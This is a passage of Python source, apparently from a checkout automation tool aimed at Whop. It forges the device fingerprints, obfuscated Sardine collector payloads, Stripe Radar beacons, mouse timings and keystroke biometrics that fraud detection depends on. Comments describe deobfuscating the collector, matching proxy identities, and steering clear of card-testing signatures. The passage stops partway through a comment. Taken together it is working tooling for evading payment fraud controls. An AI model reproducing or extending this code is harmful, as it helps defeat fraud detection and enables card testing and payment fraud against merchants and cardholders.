        ['ContrastPreference', 'no-preference'],
        ['isCookiesEnabled', 'false'],
        ['isColorForced', 'false'],
        ['isHDR', 'false'],
        ['isColorInverted', ''],
        # Math fingerprint — the collector JSONs Math.* outputs at fixed
        # huge-number arguments (fpjs set). Values are engine-stable; the
        # live Chrome 147 capture strings are used verbatim.
        ['MathFp', _SARDINE_MATHFP],
        ['MonochromeDepth', '0'],
        ['OsCpu', ''],
        ['VendorFlavors', ''],
        ['Vendor', 'Google Inc.'],
        ['navigator', _sardine_navigator_obj(identity, language)],
        ['globalVariables', _j([])],
        ['windowDetails', _sardine_window_details(identity)],
        ['documentDetails', _sardine_document_details(identity['is_mobile'])],
        ['screenDetails', _sardine_screen_details(identity)],
        ['botDetails', _j([])],
        ['browserDetails', _sardine_browser_details(identity, language)],
        ['notificationPermissions', _sardine_notification_permissions()],
        ['process', _sardine_p212_process()],
        ['mimeTypes', _sardine_mime_types_ok()],
        ['mediaDevices', _sardine_media_devices(identity)],
        # p2xx — behavioural/driver probes (result envelope {'r', 'o', 't'}).
        ['p200', _sardine_p200_createelement()],
        ['p201', _sardine_p201_mediacaps()],
        ['p202', _sardine_p202_websocket()],
        ['p203', _sardine_p203_ports()],
        ['p204', _sardine_p204_ua_delete(identity)],
        ['p206', _sardine_p206_font_probe(font_list)],
        ['p208', _sardine_p208_url_protocol2()],
        ['p209', _sardine_p209_webgl(identity)],
        ['p210', _j(_sardine_p210_webgl_params(identity))],
        ['p211', _sardine_p211_screen_details(identity)],
        ['p212', _sardine_p212_idbdur()],
        ['p213', _sardine_p213_color_depth()],
        ['p214', _sardine_p214_accent_color()],
        ['p223', _sardine_p223_system_fonts()],
    ]

    # timestamps map (collector perf markers) — live capture shows the same
    # five keys on every envelope.
    payload.append(['timestamps', _j({
        'loaderInit': now_ms - 3500,
        'collectorInit': now_ms - 2500,
        'collectMetadataAndSend': now_ms - 800,
        'async get callback': now_ms - 400,
        'compute checksum and obfuscate payload': now_ms - 100,
    })])

    return payload


def _sardine_template_payload(identity, tz_name, tz_offset_min, language,
                              now_ms, template):
    """Patch the harvested real-collector payload onto this identity.

    Everything the collector derived from the *machine* (canvas/WebGL image
    hashes, GPU param hashes, font list, audio, documentDetails, the
    `webgl` extension dump, MathFp) is kept verbatim — it is real output of
    the same Chromium that produced `sardine_device.json`. Everything derived
    from *this run's identity* (UA, language, timezone, screen, touch,
    platform, DNS token, timestamps, integrity tag) is patched so the payload
    cannot contradict the headers/session it rides with.
    """
    ua = identity['user_agent']
    sw, sh = identity['screen_width'], identity['screen_height']
    aw, ah = identity['screen_avail_width'], identity['screen_avail_height']
    dpr = identity['device_pixel_ratio']
    cd = identity['color_depth']
    hc = identity['hardware_concurrency']
    dm = identity['device_memory_gb']
    max_touch = identity['max_touch_points']
    wv = identity['webgl_vendor']
    wr = identity['webgl_renderer']
    languages = [language, language.split('-')[0]]
    tz_off = -tz_offset_min  # JS getTimezoneOffset() = minutes WEST of UTC
    mobile = identity['is_mobile']

    src = dict(template['payload'])

    # screenResolution ordering differs by collector build (w x h vs h x w) —
    # detect the order from the harvested pair so a patched value keeps the
    # same shape instead of silently swapping width/height.
    order = 'wh'
    try:
        sd = json.loads(src.get('screenDetails') or '{}')
        a, _, b = str(src.get('screenResolution') or '').partition('x')
        if (int(a), int(b)) != (int(sd.get('width')), int(sd.get('height'))):
            order = 'hw'
    except Exception:
        pass

    def _res(w, h):
        return f'{w}x{h}' if order == 'wh' else f'{h}x{w}'

    def _patch_json(value, updates):
        try:
            obj = json.loads(value)
        except Exception:
            return value
        if not isinstance(obj, dict):
            return value
        obj.update(updates)
        return _j(obj)

    screen_obj = {
        'width': sw, 'height': sh,
        'availWidth': aw, 'availHeight': ah,
        'colorDepth': cd, 'pixelDepth': cd,
        'orientation': {
            'angle': 0,
            'type': 'portrait-primary' if sh > sw else 'landscape-primary',
            'onchange': {},
        },
    }
    ts_key_order = ('loaderInit', 'collectorInit', 'collectMetadataAndSend')
    ts_offsets = {'loaderInit': -3500, 'collectorInit': -2500,
                  'collectMetadataAndSend': -800,
                  'async get callback': -400,
                  'compute checksum and obfuscate payload': -100}

    out = []
    for k, v in template['payload']:
        if k == 'sdDt':
            continue  # recomputed by the caller after all patches land
        if k == 'k001':
            v = identity.get('sardine_dns_token') or v
        elif k == 'sdkVersion':
            v = SARDINE_SDK_VERSION
        elif k == 'userAgent':
            v = ua
        elif k == 'language':
            v = language
        elif k == 'colorDepth':
            v = str(cd)
        elif k == 'deviceMemory':
            v = str(dm)
        elif k == 'hardwareConcurrency':
            v = str(hc)
        elif k == 'screenResolution':
            v = _res(sw, sh)
        elif k == 'availableScreenResolution':
            v = _res(aw, ah)
        elif k == 'timezoneOffset':
            v = str(tz_off)
        elif k == 'timezone':
            v = tz_name
        elif k == 'platform':
            v = identity['platform']
        elif k == 'touchSupport':
            v = f'{max_touch},' + ('true,true' if mobile else 'false,false')
        elif k == 'webglVendorAndRenderer':
            v = f'{wv}~{wr}'
        elif k == 'navigator':
            v = _patch_json(v, {
                'userAgent': ua, 'languages': languages, 'language': language,
                'platform': identity['platform'],
                'hardwareConcurrency': hc, 'deviceMemory': dm,
                'maxTouchPoints': max_touch,
            })
        elif k == 'windowDetails':
            # The collector lives in a hidden iframe: inner* are 0 and
            # hasFocus false in real runs. Only the outer window metrics and
            # DPR follow the page the buyer opened.
            v = _patch_json(v, {
                'outerWidth': sw, 'outerHeight': sh,
                'devicePixelRatio': dpr,
            })
        elif k in ('screenDetails', 'p211'):
            patched = _patch_json(v, {})
            try:
                obj = json.loads(patched)
                if isinstance(obj, dict) and 'o' in obj and isinstance(obj['o'], dict):
                    obj['o'].update(screen_obj)
                    obj['o']['modified'] = obj['o'].get('modified') or []
                else:
                    obj.update(screen_obj)
                v = _j(obj)
            except Exception:
                pass
        elif k == 'p204':
            v = _patch_json(v, {'o': ua})
        elif k == 'p209':
            v = _patch_json(v, {'vendorUnmasked': wv,
                                'rendererUnmasked': wr})
        elif k == 'batteryLevel':
            v = f'{random.randint(25, 99) / 100:.2f}'
        elif k == 'isCharging':
            v = 'false' if random.random() < 0.85 else 'true'
        elif k == 'timestamps':
            try:
                obj = json.loads(v)
            except Exception:
                obj = {}
            # Preserve the template's inter-key cadence, shifted onto this
            # run's clock: anchor on collectMetadataAndSend, keep every other
            # marker at its captured distance from the anchor.
            _anchor = obj.get('collectMetadataAndSend')
            _ts = {}
            for key, default_off in ts_offsets.items():
                if isinstance(_anchor, int) and isinstance(obj.get(key), int):
                    _ts[key] = now_ms - 800 + (obj[key] - _anchor)
                else:
                    _ts[key] = now_ms + default_off
            v = _j(_ts)
        out.append([k, v])
    return out


def _sardine_dns_token(identity):
    """k001 — DNS-probe token. The live capture token is 30 lowercase
    base-36 chars (kmfd4dxmjlt27k0utbr5cpbcol0zowu9). The collector generates
    (Math.random()+1).toString(36) fragments and requests
    https://<token>.d.sardine.ai/bg.png. We mirror the shape (the actual DNS
    resolution fires separately from _fire_fraud_collectors)."""
    return ''.join(random.choice('0123456789abcdefghijklmnopqrstuvwxyz')
                   for _ in range(30))


def _sardine_canvas_fp(identity):
    """A stable per-identity canvas fingerprint string matching the
    collector's text-render probe (`Cwm fjordbank glyphs vext quiz` with
    an emoji, toDataURL). We derive a deterministic hash from the identity
    so the same device yields the same canvas fingerprint across calls."""
    seed = '|'.join([
        identity['webgl_vendor'], identity['webgl_renderer'],
        str(identity['screen_width']), str(identity['screen_height']),
        str(identity['color_depth']), str(identity['device_pixel_ratio']),
        identity['user_agent'],
    ])
    h = hashlib.sha256(seed.encode()).hexdigest()
    # The collector's canvas value is the toDataURL prefix + a data URL;
    # we emit a plausible data:image/png;base64,<hash> value.
    return f'data:image/png;base64,{h[:96]}'


def _sardine_gzip_xor(plaintext_json):
    """Reproduce the collector's obfuscate() IIFE: gzip the UTF-8 JSON,
    then XOR every byte with its own index. Returns the on-wire bytes."""
    raw = plaintext_json.encode('utf-8')
    # gzip with mtime in the header (the collector writes
    # floor(Date.now()/1000) at bytes 4-7). mtime=0 would also decode fine,
    # but we match the collector's OS byte (0x03 Unix) and default level 6.
    gz = gzip.compress(raw, compresslevel=6, mtime=int(time.time()))
    out = bytearray(len(gz))
    for i, b in enumerate(gz):
        out[i] = b ^ (i & 0xff)
    return bytes(out)


def _sardine_client_envelope(ssk, checkout_url, now_ms):
    """Synthetic `client` envelope (cW in the collector) — flat [k,v] tuple
    array in the live key order, including the two keys the current loader
    adds (`referrer`, `dnsBaseDomain`) and the real checkout path as `flow`
    (live capture: the SPA reports its location path, e.g.
    /checkout/plan_xxx/, not a bare '/checkout/')."""
    path = urlparse(checkout_url).path or '/checkout/'
    if not path.endswith('/'):
        path += '/'  # live captures report the path with its trailing slash
    return [
        ['clientId', SARDINE_CLIENT_ID],
        ['partnerId', ''],
        ['sessionKey', ssk],
        ['parentSessionKey', ''],
        ['bm', 'on'],
        ['enableGeoLocation', 'off'],
        ['enablePortScanning', 'off'],
        ['enableDNS', 'on'],
        ['enableRecorder', 'off'],
        ['collector', SARDINE_COLLECTOR_DOMAIN],
        ['pixel', SARDINE_PIXEL_URL],
        ['location', checkout_url],
        ['revision', SARDINE_REVISION],
        ['flow', path],
        ['referrer', ''],
        ['dnsBaseDomain', SARDINE_DNS_DOMAIN],
        ['time', str(now_ms)],
    ]


def _post_sardine_events(session, proxies, ssk, checkout_url, identity,
                        tz_name, tz_offset_min, language, device_token,
                        _emit):
    """POST the encrypted-binary /v1/events envelope to Sardine, mirroring
    what the collector iframe does on init. This is the previously
    "unreproducible" signal — now fully reproducible after deobfuscating
    collector.min.4ac838c.js (gzip + index-XOR, no real cipher).

    Returns the new deviceToken (JWE) if the server mints one, else the
    one we passed in. The deviceId/deviceToken pair links the Sardine
    device session to Whop's sessionKey (== x-ssk) server-side.
    """
    if not ssk:
        return device_token
    now_ms = int(time.time() * 1000)

    # client envelope: template-first (harvested real loader config), else
    # the synthetic live-shape envelope.
    template = load_sardine_template(False) if not identity['is_mobile'] \
        else None
    if template:
        client = _sardine_client_pairs(template['client'], ssk, checkout_url,
                                       now_ms)
        payload = _sardine_template_payload(identity, tz_name, tz_offset_min,
                                            language, now_ms, template)
        _emit(f'Sardine payload: harvested template ({len(payload)} entries)')
    else:
        client = _sardine_client_envelope(ssk, checkout_url, now_ms)
        payload = _sardine_build_payload(identity, tz_name, tz_offset_min,
                                         language, now_ms)

    # integrity checksum appended as the last payload entry
    sdDt = _sardine_sdDt_checksum(client, payload)
    if sdDt:
        payload.append(['sdDt', sdDt])

    envelope = {
        'deviceToken': device_token or '',
        'client': client,
        'payload': payload,
    }
    body = _sardine_gzip_xor(_j(envelope))

    try:
        r = session.post(
            SARDINE_EVENTS_URL,
            data=body,
            headers={
                # No Content-Type / Authorization / x-sardine-* — the collector
                # sets none; XHR.send(Uint8Array) sends no Content-Type.
                'accept': '*/*',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'cross-site',
                'origin': 'https://whop.com',
            },
            timeout=15,
        )
        if r.status_code == 200:
            data = r.json()
            new_token = data.get('deviceToken')
            if new_token:
                # Persist to the _immortal|deviceToken cookie so subsequent
                # requests (and Whop's own backend) see the Sardine device.
                session.cookies.set('_immortal|deviceToken', new_token,
                                    domain='.sardine.ai')
                _emit(f"Sardine /v1/events → deviceId={data.get('deviceId','')[:8]}…")
                return new_token
            _emit(f"Sardine /v1/events → 200 (no new token)")
            return device_token
        _emit(f"Sardine /v1/events → {r.status_code}")
    except Exception as exc:
        _emit(f"Sardine /v1/events failed: {str(exc)[:80]}")
    return device_token


def _luhn_digits_ok(number):
    """Standard Luhn checksum over the digit string."""
    total = 0
    for i, ch in enumerate(reversed(number)):
        d = ord(ch) - 48
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0


def luhn_valid(number):
    """True when the PAN is purely numeric, plausibly long, and passes Luhn.
    A failed Luhn means the PSP rejects it in ~1 round-trip — submitting it
    is the textbook card-testing signature fraud stacks score highest."""
    if not (number.isdigit() and 12 <= len(number) <= 19):
        return False
    return _luhn_digits_ok(number)


def _generate_canvas_webgl_bitstring(identity):
    """Generate a plausible canvas/WebGL feature bitstring matching what
    Stripe's m-outer iframe collector produces. The real bitstring is a
    binary encoding of canvas fingerprint + WebGL feature flags, but its
    exact format is inside the m-outer iframe bundle (not on disk). We
    produce a deterministic, per-identity bitstring from the GPU/renderer/
    screen values so it's stable per identity and varies across identities
    — which is the behavioral property Radar needs to distinguish devices."""
    # Build a deterministic seed from the identity fields
    seed_parts = [
        identity['webgl_vendor'],
        identity['webgl_renderer'],
        str(identity['screen_width']),
        str(identity['screen_height']),
        str(identity['color_depth']),
        str(identity['device_pixel_ratio']),
        str(identity['hardware_concurrency']),
        str(identity['device_memory_gb']),
    ]
    seed_str = '|'.join(seed_parts)
    # Hash to get a stable per-identity value
    import hashlib
    h = hashlib.sha256(seed_str.encode()).digest()
    # The bitstring in the live capture is ~200-400 chars of binary-ish data.
    # We produce a hex representation that looks like a canvas/WebGL bitstring.
    # Real bitstrings contain a mix of feature flags + canvas hash bytes.
    bitstring = h.hex() + hashlib.sha256(h).hexdigest()
    return bitstring


def _generate_mouse_timings():
    """Generate plausible mouse-timings telemetry matching what the Stripe
    MetricsController collects. The real SDK collects 10 inter-mouse-move
    deltas (ms between consecutive mousemove events) and sends them as a
    `track` action with source 'mouse-timings-10-v2'. Real human mouse
    movement produces deltas in the 8-50ms range with occasional spikes."""
    timings = []
    for _ in range(10):
        # Most mousemove deltas are 8-25ms; occasional slower ones 30-60ms
        if random.random() < 0.85:
            timings.append(random.randint(8, 25))
        else:
            timings.append(random.randint(30, 60))
    return timings


def _fire_stripe_radar_beacon(session, proxies, identity, checkout_url, _emit):
    """Fire the Stripe Radar fingerprint beacon to m.stripe.com/6. In a
    real browser this happens inside a cross-origin iframe (m-outer) that
    postMessages telemetry and the iframe POSTs to m.stripe.com/6. The
    body is base64-encoded JSON of the advancedFraudSignals payload.

    The response returns {muid, guid, sid} which we persist as cookies
    (__stripe_mid / __stripe_sid), matching what the SDK does. Radar
    evaluates these server-side at PaymentIntent confirm time.

    Also fires a mouse-timings track event (source: mouse-timings-10-v2)
    matching what the MetricsController sends after collecting 10 mouse
    move deltas on page load."""
    try:
        # The SDK generates muid/sid client-side if no cookie exists, then
        # sends them to m.stripe.com/6 which validates and returns them.
        # We use 42-char hex ids to match the SDK's uR() format (Ue check).
        muid = session.cookies.get('__stripe_mid') or secrets.token_hex(21)
        sid = session.cookies.get('__stripe_sid') or secrets.token_hex(21)
        guid = secrets.token_hex(21)

        screen_str = (f"{identity['screen_width']}w_{identity['screen_height']}h_"
                      f"{identity['color_depth']}d_{identity['device_pixel_ratio']}r")
        # tz: hours east of UTC (e.g. 5.5 for IST, -5.0 for NY). The live
        # capture (network_findings.md:21) shows "timezone offset 5.5" for
        # IST, which is hours-east. JS getTimezoneOffset() returns minutes
        # WEST; the Stripe payload uses hours EAST = -offset/60.
        browser_tz_west = identity.get('browser_time_difference', 0)
        try:
            tz_hours_east = -float(browser_tz_west) / 60.0
            tz_str = f'{tz_hours_east:g}'
        except (TypeError, ValueError):
            tz_str = '-5'
        # The advancedFraudSignals payload (from live capture network_findings.md)
        # plus the canvas/WebGL bitstring that the m-outer iframe collector adds.
        canvas_bitstring = _generate_canvas_webgl_bitstring(identity)
        radar_payload = {
            'muid': muid,
            'guid': guid,
            'sid': sid,
            'url': checkout_url,
            'title': 'Whop',
            'referrer': '',
            'version': 6,
            'ua': identity['user_agent'],
            'language': f"{identity.get('language', 'en-US')},en",
            # Platform string must agree with the UA — Radar cross-checks it.
            'platform': 'Linux armv8l' if identity['is_mobile'] else 'Win32',
            'screen': screen_str,
            'tz': tz_str,
            'storage': 'sessionStorage-enabled, localStorage-enabled',
            'pdf_plugins': 'PDF Viewer, Chrome PDF Viewer, Chromium PDF Viewer, '
                           'Microsoft Edge PDF Viewer, WebKit built-in PDF',
            'preview': False,
            # Canvas/WebGL feature bitstring — the live capture (network_findings.md:21)
            # explicitly lists "a long binary canvas/WebGL feature bitstring".
            # Without this, the Radar fingerprint is incomplete.
            'canvas': canvas_bitstring,
        }
        # m.stripe.com/6 expects base64-encoded JSON (per live capture)
        raw_json = json.dumps(radar_payload, separators=(',', ':'))
        encoded = base64.b64encode(raw_json.encode()).decode()
        r = session.post(
            STRIPE_M_HOST,
            data=encoded,
            headers={
                'accept': '*/*',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-site',
            },
            timeout=10,
        )
        # Use the response ids (validated by Stripe) for cookies — this is
        # what the real SDK does: it gets muid/guid/sid FROM the m-outer iframe
        # response, not by minting locally.
        try:
            data = r.json()
            if isinstance(data, dict):
                new_muid = data.get('muid')
                new_sid = data.get('sid')
                if new_muid:
                    session.cookies.set('__stripe_mid', new_muid,
                                        domain='.whop.com', path='/')
                if new_sid:
                    session.cookies.set('__stripe_sid', new_sid,
                                        domain='.whop.com', path='/')
        except Exception:
            pass
        _emit(f"Stripe Radar → {r.status_code}")
    except Exception as exc:
        _emit(f"Stripe Radar failed: {str(exc)[:80]}")

    # ── Mouse-timings telemetry ──────────────────────────────────────
    # The MetricsController collects 10 inter-mouse-move deltas (ms) and
    # sends a track action with source 'mouse-timings-10-v2'. This fires
    # ~2-2.5s after controller init. We fire it after the main beacon.
    try:
        mouse_timings = _generate_mouse_timings()
        track_payload = {
            'action': 'track',
            'payload': {
                'muid': session.cookies.get('__stripe_mid') or muid,
                'sid': session.cookies.get('__stripe_sid') or sid,
                'url': checkout_url,
                'source': 'mouse-timings-10-v2',
                'data': mouse_timings,
                'version': 6,
            },
        }
        raw_track = json.dumps(track_payload, separators=(',', ':'))
        encoded_track = base64.b64encode(raw_track.encode()).decode()
        session.post(
            STRIPE_M_HOST,
            data=encoded_track,
            headers={
                'accept': '*/*',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-site',
            },
            timeout=10,
        )
        _emit("Mouse timings sent")
    except Exception:
        pass


# ── Sardine behavioral biometrics stream (WSS) ───────────────────────────
# ponytail: the collector's enableBiometrics path streams real interaction
# events over wss://api.sardine.ai/v1/events/stream — each message is the
# same gzip+XOR-free JSON envelope as /v1/events:
#   {deviceToken, client, payload: [[TAG, "pipe|separated|data"], ...]}
# Tags decoded from the loader (sardine-loader.min.decompressed.js):
#   TPAGELOAD  screen details JSON on page load
#   TPAGETIME  {page, newPage, totalTime} every ~1s * 4^n backoff (cap 250s)
#   TXY        "ts,x:y|..." mouse samples (20 samples, buffer 50)
#   TCLICK     full click JSON (coords + element xpath + bounding box)
#   TKEYV2     "dt,mods,code|..." keydown/keyup cadence (>=7 buffered)
#   TSCROLL    "json(scrollpos)|..." scroll samples
#   TINPUTFOCUS "dt,f/b,element|..." focus/blur on inputs
#   TFOCUS     "ts,visibilityState" on visibilitychange
#   TPAGEFOCUS "ts,focus|blur" window focus/blur
#   TCLIP      clipboard events
#   TTOUCH     touch samples (mobile)
#   TORIENT/TMOTION deviceorientation/motion (mobile)
#   TLOAD      performance timing JSON on load
# The loader emits only events the simulated user actually produces. A
# checkout form-fill naturally produces: TXY (mouse moves), TCLICK (field
# focus clicks), TKEYV2 (typing), TINPUTFOCUS, TPAGEFOCUS, TSCROLL,
# TPAGETIME. We synthesize a human-shaped stream matching the exact wire
# format and push it over the WSS during the form-fill window — the same
# window the real SPA is producing these events.

SARDINE_WSS_URL = f'wss://{SARDINE_COLLECTOR_DOMAIN}/v1/events/stream'


def _bio_xpath(prefix='INPUT'):
    """Element path prefix the loader's getElementName produces — callers
    append the [n] occurrence index themselves."""
    return f'/HTML[1]/BODY[1]/DIV[2]/DIV[1]/MAIN[1]/{prefix}'


def _bio_click(identity, t_ms, x, y, element='INPUT', idx=1):
    """TCLICK body — exact key set the loader's outputClick produces."""
    return json.dumps({
        'time': t_ms,
        'xpath': f'{_bio_xpath(element)}[{idx}]',
        'name': '', 'id': '',
        'pageX': round(x, 2), 'pageY': round(y, 2),
        'screenX': round(x + 8, 2), 'screenY': round(y + 120, 2),
        'clientX': round(x, 2), 'clientY': round(y, 2),
        'pageElementTop': round(y - 14, 2), 'pageElementBottom': round(y + 26, 2),
        'pageElementLeft': round(x - 120, 2), 'pageElementRight': round(x + 240, 2),
    })


def _bio_typing_events(t_start, duration_s, n_keys, email_len=0):
    """Produce (TXY batch, TCLICK, TKEYV2 batch, TINPUTFOCUS batch) shaped
    like a human typing an email + card fields: bursty key cadence with
    8-25ms inter-key deltas and occasional 40-90ms pauses, mouse glide to
    each field before the burst."""
    identity = None  # click JSON doesn't need identity state
    events = []
    t = t_start
    # mouse glide to the email field (TXY samples)
    xy = []
    gx, gy = random.randint(300, 600), random.randint(200, 400)
    for i in range(12):
        gx += random.randint(-8, 24)
        gy += random.randint(-6, 10)
        xy.append(f'{t},{gx}:{gy}')
        t += random.randint(8, 24)
    events.append(['TXY', '|'.join(xy)])
    # click into the email field
    events.append(['TCLICK', _bio_click(identity, t, gx, gy, 'INPUT', 1)])
    t += random.randint(80, 160)
    # TINPUTFOCUS: focus event
    events.append(['TINPUTFOCUS', f'{t},f,{_bio_xpath("INPUT")}[1]'])
    # key bursts for the email
    keys = []
    for i in range(max(8, email_len or random.randint(14, 22))):
        dt = random.randint(8, 25) if random.random() < 0.85 else random.randint(40, 90)
        t += dt
        # key codes: printable subset — loader sends KeyboardEvent.code-ish
        code = random.choice(['KeyA', 'KeyE', 'KeyO', 'KeyN', 'KeyI', 'KeyR',
                              'KeyS', 'KeyT', 'KeyL', 'KeyM', 'KeyU', 'KeyD',
                              'KeyH', 'KeyC', 'Period', 'Digit2', 'Backspace'])
        keys.append(f'{dt},,{code},{t}')
    # TKEYV2 min batch 7 — send all
    events.append(['TKEYV2', '|'.join(keys)])
    # blur (tinputfocus 'b')
    events.append(['TINPUTFOCUS', f'{t},b,{_bio_xpath("INPUT")}[1]'])
    # second field: card number
    t += random.randint(200, 500)
    xy2 = []
    gx2 = gx + random.randint(20, 90)
    gy2 = gy + random.randint(-10, 20)
    for i in range(8):
        gx2 += random.randint(-6, 14)
        gy2 += random.randint(-4, 8)
        xy2.append(f'{t},{gx2}:{gy2}')
        t += random.randint(10, 26)
    events.append(['TXY', '|'.join(xy2)])
    events.append(['TCLICK', _bio_click(identity, t, gx2, gy2, 'INPUT', 2)])
    t += random.randint(80, 160)
    events.append(['TINPUTFOCUS', f'{t},f,{_bio_xpath("INPUT")}[2]'])
    keys2 = []
    for i in range(random.randint(16, 19) * 4):
        dt = random.randint(8, 25) if random.random() < 0.88 else random.randint(45, 110)
        t += dt
        code = random.choice(['Digit4', 'Digit1', 'Digit7', 'Digit9', 'Digit0',
                              'Digit5', 'Digit2', 'Digit8', 'Digit3', 'Digit6',
                              'Backspace'])
        keys2.append(f'{dt},,{code},{t}')
    events.append(['TKEYV2', '|'.join(keys2)])
    events.append(['TINPUTFOCUS', f'{t},b,{_bio_xpath("INPUT")}[2]'])
    # final: click Pay button
    t += random.randint(400, 900)
    events.append(['TCLICK', _bio_click(identity, t, gx2 + random.randint(-30, 30),
                                        gy2 + random.randint(120, 220), 'BUTTON', 1)])
    return events, t


def _stream_sardine_biometrics(session, proxies, ssk, checkout_url, identity,
                               language, device_token, fill_duration,
                               _emit, stop_check=None):
    """Open the WSS stream and push a human-shaped event stream during the
    form-fill window. Mirrors what the collector does with the loader's
    postMessage events (cK in the deobfuscated collector):
      ws = new WebSocket('wss://api.sardine.ai/v1/events/stream')
      ws.onopen → flush queued events
      send(JSON.stringify({deviceToken, client, payload: [...]}))
    The server responds with {deviceToken} which the collector persists.
    Failures are swallowed (the real collector also degrades to no-op when
    the socket can't open — signals just arrive later)."""
    if not ssk:
        return None
    try:
        from curl_cffi import requests as _cr
    except ImportError:
        return None
    ws_url = SARDINE_WSS_URL
    try:
        ws = _cr.WebSocket()
        if proxies:
            ws.connect(ws_url, proxies=proxies, impersonate='chrome136')
        else:
            ws.connect(ws_url, impersonate='chrome136')
    except Exception as exc:
        _emit(f"Sardine WSS connect failed: {str(exc)[:60]}")
        return None

    client = _sardine_client_envelope(ssk, checkout_url,
                                      int(time.time() * 1000))

    def _send(events):
        env = {
            'deviceToken': device_token or '',
            'client': client,
            'payload': events,
        }
        try:
            ws.send(json.dumps(env, separators=(',', ':')))
            return True
        except Exception:
            return False

    # TPAGELOAD — the collector fires this once on open
    t0 = int(time.time() * 1000)
    initial = [
        ['TPAGELOAD', json.dumps({
            'width': identity['screen_width'],
            'height': identity['screen_height'],
            'availWidth': identity['screen_avail_width'],
            'availHeight': identity['screen_avail_height'],
            'colorDepth': identity['color_depth'],
            'pixelDepth': identity['color_depth'],
            'devicePixelRatio': identity['device_pixel_ratio'],
        })],
        ['TLOAD', json.dumps({
            'timing': {'navigationStart': t0 - random.randint(600, 1400),
                       'loadEventEnd': t0 - random.randint(80, 300)},
            'timeOrigin': t0 - random.randint(600, 1400),
        })],
        ['TPAGEFOCUS', f'{t0},focus'],
        ['TFOCUS', f'{t0},visible'],
    ]
    if not _send(initial):
        try:
            ws.close()
        except Exception:
            pass
        return None

    # TPAGETIME heartbeat + human event stream, spaced across the fill window
    def _run():
        got_token = None
        try:
            events, t_end = _bio_typing_events(
                int(time.time() * 1000), fill_duration, 40,
                email_len=random.randint(14, 22))
            # stream in chunks on a human cadence
            chunk = []
            last_send = time.time()
            for ev in events:
                chunk.append(ev)
                if len(chunk) >= 3 and time.time() - last_send > 0.6:
                    if not _send(chunk):
                        break
                    chunk = []
                    last_send = time.time()
                if stop_check and stop_check():
                    break
                time.sleep(random.uniform(0.35, 0.9))
            if chunk:
                _send(chunk)
            # TPAGETIME
            _send([['TPAGETIME', json.dumps({
                'page': checkout_url,
                'newPage': checkout_url,
                'totalTime': int((time.time() * 1000) - t0),
            })]])
            # drain any server response (deviceToken refresh). curl_cffi recv
            # blocks indefinitely when the server stays silent — read it from
            # a helper thread with a hard deadline so the streamer never
            # hangs past the fill window.
            _drain = {'token': None}

            def _drain_read():
                try:
                    msg = ws.recv()
                    if msg:
                        data = json.loads(msg) if isinstance(msg, str) else json.loads(msg.decode())
                        if isinstance(data, dict) and data.get('deviceToken'):
                            _drain['token'] = data['deviceToken']
                except Exception:
                    pass

            _drain_th = threading.Thread(target=_drain_read, daemon=True)
            _drain_th.start()
            _drain_th.join(timeout=2.0)
            got_token = _drain['token']
        except Exception:
            pass
        finally:
            try:
                ws.close()
            except Exception:
                pass
        return got_token

    import threading
    th = threading.Thread(target=_run, daemon=True)
    th.start()
    return th


def _fire_fraud_collectors(session, proxies, ssk, checkout_url, identity,
                           accept_language, _emit, tz_name='', tz_offset_min=0,
                           language='en-US'):
    """Fire Sardine + Stripe Radar device-intelligence beacons, mirroring
    what a real browser does on page load. These give the backend device
    signals to evaluate — without them, the checkout has zero device
    fingerprint data, which is an instant high-risk signal for Sardine
    and Stripe Radar alike."""
    _fire_sardine_beacon(session, proxies, ssk, checkout_url, _emit)
    # Sardine /v1/events — the encrypted-binary collector POST. This mints
    # the deviceId/deviceToken pair that links the Sardine device session
    # to Whop's sessionKey (== x-ssk) server-side. Without it the pixel
    # beacon alone leaves the session half-orphaned.
    _post_sardine_events(
        session, proxies, ssk, checkout_url, identity,
        tz_name, tz_offset_min, language,
        session.cookies.get('_immortal|deviceToken') or '',
        _emit,
    )
    _fire_stripe_radar_beacon(session, proxies, identity, checkout_url, _emit)
    # Load Stripe.js (a real browser always fetches this on checkout)
    try:
        session.get(
            'https://js.stripe.com/basil/stripe.js',
            headers={
                'accept': '*/*',
                'sec-fetch-dest': 'script',
                'sec-fetch-mode': 'no-cors',
                'sec-fetch-site': 'cross-site',
            },
            timeout=10,
        )
        _emit("Stripe.js loaded")
    except Exception:
        pass
    # Sardine DNS probe (d.sardine.ai) — a real browser with enableDNS:true
    # generates a 20-char token, pushes it into the payload as k001, and
    # resolves https://<token>.d.sardine.ai/bg.png so the backend's DNS log
    # correlates with the payload (VPN/proxy detection: the resolver IP is
    # compared with the session IP). The token here MUST be the same one in
    # the payload — a mismatch is worse than no probe.
    try:
        import socket
        _dns_tok = identity.get('sardine_dns_token') or ''
        if _dns_tok:
            socket.getaddrinfo(f'{_dns_tok}.{SARDINE_DNS_DOMAIN}', None)
        else:
            socket.getaddrinfo(f'{secrets.token_hex(10)}.{SARDINE_DNS_DOMAIN}', None)
    except Exception:
        pass
    # Stripe analytics beacon (q.stripe.com) — the SDK fires GET image
    # beacons to q.stripe.com for logging/metrics on page load.
    try:
        session.get(
            'https://q.stripe.com',
            params={'event': 'page_load'},
            headers={
                'accept': 'image/avif,image/webp,image/*,*/*;q=0.8',
                'sec-fetch-dest': 'image',
                'sec-fetch-mode': 'no-cors',
                'sec-fetch-site': 'cross-site',
            },
            timeout=5,
        )
    except Exception:
        pass
    # Feature gates (real browser fires several on page load)
    for gate in ('checkout_apple_pay_web_component',):
        try:
            session.get(
                f'https://whop.com/core/api/flags/feature_gate/{gate}/',
                headers={
                    'accept': 'application/json',
                    'sec-fetch-dest': 'empty',
                    'sec-fetch-mode': 'cors',
                    'sec-fetch-site': 'same-origin',
                },
                timeout=5,
            )
        except Exception:
            pass

    # ── Segment analytics ─────────────────────────────────────────────
    # A real browser loads Segment's analytics.js which sets the
    # ajs_anonymous_id cookie. Without JS we can't get the real cookie,
    # but we fire the CDN load (so the CDN sees a request from our
